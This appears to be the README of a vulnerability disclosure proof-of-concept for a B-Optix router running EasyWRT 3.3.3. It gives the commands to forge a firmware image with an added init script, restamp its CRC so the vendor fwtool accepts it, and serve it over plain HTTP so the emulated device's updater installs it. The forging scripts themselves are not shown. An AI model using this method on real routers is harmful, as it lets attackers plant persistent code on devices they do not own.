# B03-16 PoC — B-Optix BO-RT622-G31 (EasyWRT 3.3.3): forged firmware accepted and flashed

All scripts below are the ones used on 2026-12-29 on the Tsinghua server. Raw outputs of the runs are kept in
`logs/` (static + qemu-user) and `emu/logs/run3/` (full-system QEMU). Paths that were absolute during the run
(`.../BO-RT622-G31__B03-16/_work/...`) are written here as `<work>`; scratch was deleted afterwards.

## 1. Forge the image (no key needed)

```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH   # unsquashfs / mksquashfs
python3 -I poc/forge_image.py <vendor.bin> <work>/forge tampered.bin
# -> adds etc/init.d/b0316poc (+ rc.d/S99b0316poc), modifies etc/banner, rebuilds the squashfs and the tar,
#    keeps the vendor metadata block, recomputes the fwtool CRC32 (0x1a8921bf -> 0x3d3066d3)
#    result: 14203096 bytes, sha256 ab418affd37582d2e9d634a485e5f3bc94480795e8d5e1e08202b59f5a504421
```

`logs/forge.txt` is the output of that run; `logs/images.sha256` lists the sha256 of every test image.

## 2. Vendor `fwtool` under qemu-user (Level 2)

```sh
qemu-aarch64 -L <rootfs> <rootfs>/usr/bin/fwtool -i /tmp/x.signature <image>; echo $?
#  vendor image                 -> exit 0
#  forgery with vendor trailer  -> "CRC error", exit 1      (logs/fwtool_qemu_tampered_nocrc.txt)
#  forgery, CRC recomputed      -> exit 0, .signature == vendor metadata (logs/fwtool_qemu_tampered.txt)
#  vendor image w/o metadata    -> "Data not found", exit 1
```

## 3. Full-system QEMU (Level 1)

Layout expected under `<emu>`:

```
<emu>/dl/linux, dl/initrd.gz        Debian bookworm arm64 netboot (sha256 in emu/logs/debian-netboot.sha256)
<emu>/lab/init, lab/poc-runner      = emu/guest/init, emu/guest/poc-runner
<emu>/www/                          lab HTTP root: cmd/1 cmd/2 (= emu/guest/cmd-1.sh, cmd-2.sh), mtd.ko (from initrd),
                                    orig.bin, tampered.bin, garbage.bin (64 KiB random), nometa.bin (vendor image
                                    without the last 216 bytes), update.xml (= ../update.xml), B03-16-poc-fwupdate.bin
```

```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
python3 -I poc/emu/emu_build.py <rootfs> <fit-kernel> <emu>/dl/linux <emu>/dl/initrd.gz <emu>/lab <emu>/build
#   <fit-kernel> = sysupgrade-bo-rt622-g31/kernel (the vendor FIT; only its model name is copied into the QEMU DTB)
bash poc/emu/run_vm.sh <emu> <out> 600
#   run_vm.sh = unshare -Urn python3 -I poc/emu/emu_run.py <emu> <out> 600
#   emu_run.py starts two plain-HTTP servers in the netns (:8000 lab files, :80 "update.snr.systems"),
#   boots qemu-system-aarch64 -M virt -cpu cortex-a53 -smp 2 -m 1024 -accel tcg -no-reboot
#     -kernel dl/linux -initrd build/virt.cpio -dtb build/board.dtb -append 'console=ttyAMA0,115200 ... rdinit=/lab/init'
#   (exact argv: emu/logs/run3/qemu.cmd), closes the VM through QMP.
```

In the guest the runner waits for the `fwupdate` ubus object, then executes `www/cmd/1`, `www/cmd/2`:

* `cmd-1.sh`: lab partition table (`insmod mtd.ko`, bind a text file over `/proc/mtd`), `ubus call fwupdate test`
  and `sysupgrade -T` on the vendor image, the forged image, random data (`-F` variant) and the metadata-less image.
* `cmd-2.sh`: pins `update.snr.systems` to 192.168.1.2, `ubus call fwupdate check`, then `ubus call fwupdate update`
  while polling `fwupdate state` and the process list. The device fetches `update.xml` and the forged image over
  plain HTTP, answers `error_code 0`, runs `sysupgrade -F /tmp/fwupdate.bin`, enters `sysupgrade nand …` and reboots
  (QEMU exits because of `-no-reboot`). The flash itself cannot succeed in the emulator (no UBI device).

`emu_run.py` serves `www/` as is: nothing on the host needs to impersonate HTTPS, the device asks for `http://`.

## Files

| Path | Content |
|---|---|
| `forge_image.py` | image forger (squashfs + tar + metadata + CRC32 restamp) |
| `update.xml` | descriptor served to the device (`archive=0`, `url` = forged image) |
| `emu/emu_build.py` | FIT model extraction, initramfs (vendor tree + modules + lab scripts), DTB model patch |
| `emu/emu_run.py`, `emu/run_vm.sh` | VM driver (netns, lab HTTP servers, QEMU, QMP shutdown) |
| `emu/guest/*` | guest init, command runner, the two command files |
| `emu/logs/run3/` | `driver.log`, `qemu.cmd`, `usernet.txt`, `http_server.log`, `guest.log`, `console.log`, `probes.txt` of the final run |
| `emu/logs/run2/` | earlier interactive run (rejection of the un-restamped forgery, `archive=1` failure, first end-to-end OTA) |
| `tools/` | analysis helpers used for the static evidence: `static_verify.py`, `trailer.py`, `disasm.py`, `xref*.py`, `make_shots.py` (screenshot specs) |
| `logs/` | static re-verification, disassembly listings, trailer dump, fwtool qemu-user outputs, checksums |
